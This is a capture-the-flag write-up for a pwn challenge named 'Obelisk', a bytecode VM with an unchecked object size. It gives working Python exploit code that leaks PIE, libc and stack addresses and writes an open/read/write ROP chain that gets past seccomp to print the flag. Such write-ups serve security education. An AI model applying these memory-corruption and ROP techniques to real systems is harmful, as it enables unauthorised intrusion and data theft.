# BYPASS CTF 2026-27 Quals - [Pwn] Obelisk

| Category | Points | Solved |
|---|---|---|
| Pwn | 100 | 2026-12-27 10:08 KST |

### Description

> It executes the program you send it, one instruction at a time. The flag is at `/flag.txt` on the server.
>
> `nc <server> 9104`

<br>

### Analysis

It is a VM that runs the program you send after a 4-byte length.

PIE, Full RELRO and the canary are all on.

Disassembling it showed that each instruction is 4 bytes and the opcode is the first byte xored with `0x5a`.

Instruction 1 creates an inline object in bss.

There is room for `0x40` bytes of data, but the size is taken straight from a register without any check.

![Instruction 1, which does not check the size](img/01.png)

The read and write instructions compare `offset + 8` with this size and then access the memory right away.

![The read instruction, which trusts only the size](img/02.png)

If the size is set to `-1`, it should be possible to read and write anywhere relative to `pie+0x4100`.

There are also instructions that print a register and read one from input, so I can calculate addresses from the leaked values and send them back on the same connection.

<br>

### Rabbit Hole

Locally it read the fake flag, but the first remote run got only as far as leaking the addresses and died. Hm?

```text
[*] return slot index: [42]
[*] ret slot= 0x7ffc21f7ae98
Traceback (most recent call last):
  File "/w/work/solve.py", line 46, in <module>
    r = ROP(libc)
...
ValueError: opcode EXTENDED_ARG not allowed
```

It was not a server problem: the error came from pwntools' `ROP()` while it was reading the gadget cache saved during the local run.

I changed it to find the gadgets directly with `libc.search`.

<br>

### Exploit

First I sent a program that sets the object size to `-1` and does 243 reads and 32 writes.

I read PIE, libc and `environ` in that order, and found the VM function's return address, `pie+0x1b1a`, in the 240 stack slots below `environ`.

```python
# libc: ELF opened from the attached libc.so.6, io: connection to the server. log.info and assert lines are left out
OBJ0 = 0x4100            # obj[0] inline data (relative to PIE)
VMRET = 0x1b1a           # address the VM function returns to (relative to PIE)
M64 = (1 << 64) - 1
NR, NS, NW = 3, 240, 32  # number of single reads, stack scan reads, writes

# pop rdi; ret / pop rsi; ret / pop rdx; pop r12; ret (offsets within the libc file)
G = [next(libc.search(c, executable=True)) for c in (b'\x5f\xc3', b'\x5e\xc3', b'\x5a\x41\x5c\xc3')]

ins = lambda op, b=0, c=0, s=0: bytes([op ^ 0x5a, b, c, s])
prog  = ins(9, 0) + p64(M64)                                   # r0 = -1
prog += ins(1, 0, 0)                                           # obj0.size = r0
prog += (ins(11, 1) + ins(4, 2, 0, 1) + ins(10, 2)) * (NR + NS)  # in r1; r2 = obj0[r1]; out r2
prog += (ins(11, 1) + ins(11, 3) + ins(3, 0, 1, 3)) * NW         # in r1, r3; obj0[r1] = r3
prog += ins(0)
# ...
io.send(p32(len(prog)) + prog)
io.recvuntil(b'obelisk online.\n')

def rd(off):
    io.send(p64(off & M64)); return u64(io.recvn(8))

pie = rd(0x4008 - OBJ0) - 0x4008
base = pie + OBJ0
libc.address = rd(0x3fb8 - OBJ0) - libc.sym['read']
env = rd(libc.sym['environ'] - base)

io.send(b''.join(p64((env - 8 * i - base) & M64) for i in range(NS)))
st = [u64(io.recvn(8)) for _ in range(NS)]
hit = [i for i in range(1, NS) if st[i] == pie + VMRET and st[i - 1] >> 32 == len(prog)]
ret = env - 8 * hit[0]
```

Because I did not hardcode the distance, it still worked as is even though it was 41 slots locally and 42 remotely.

The seccomp allowlist does not have `execve`, so instead of a shell I have to read `/flag.txt` with an open, read, write ROP.

```python
rdi, rsi, rdx = (libc.address + o for o in G)
path, buf = pie + 0x4300, pie + 0x4400
call3 = lambda f, a, b, c: [rdi, a, rsi, b, rdx, c] + [0] + [libc.sym[f]]
rop  = [rdi, 0, libc.sym['close']]                 # make the next open return fd 0
rop += [rdi, path, rsi, 0, libc.sym['open']]
rop += call3('read', 0, buf, 0x80) + call3('write', 1, buf, 0x80)
rop += [rdi, 0, libc.sym['_exit']]
w = [(path, u64(b'/flag.tx')), (path + 8, u64(b't'.ljust(8, b'\0')))]
w += [(ret + 8 * i, v) for i, v in enumerate(rop)]
w += [(buf + 0x90, 0)] * (NW - len(w))             # fill the remaining writes with an unused spot
io.send(b''.join(p64((a - base) & M64) + p64(v) for a, v in w))
```

```text
[*] pie     = 0x641e5fa7a000
[*] libc    = 0x77949c933000
[*] environ = 0x7ffda43e8e58
[*] return slot index: [42]
[*] ret slot= 0x7ffda43e8d08
[*] writes: 29
...
BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}
```

flag is

***BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}***
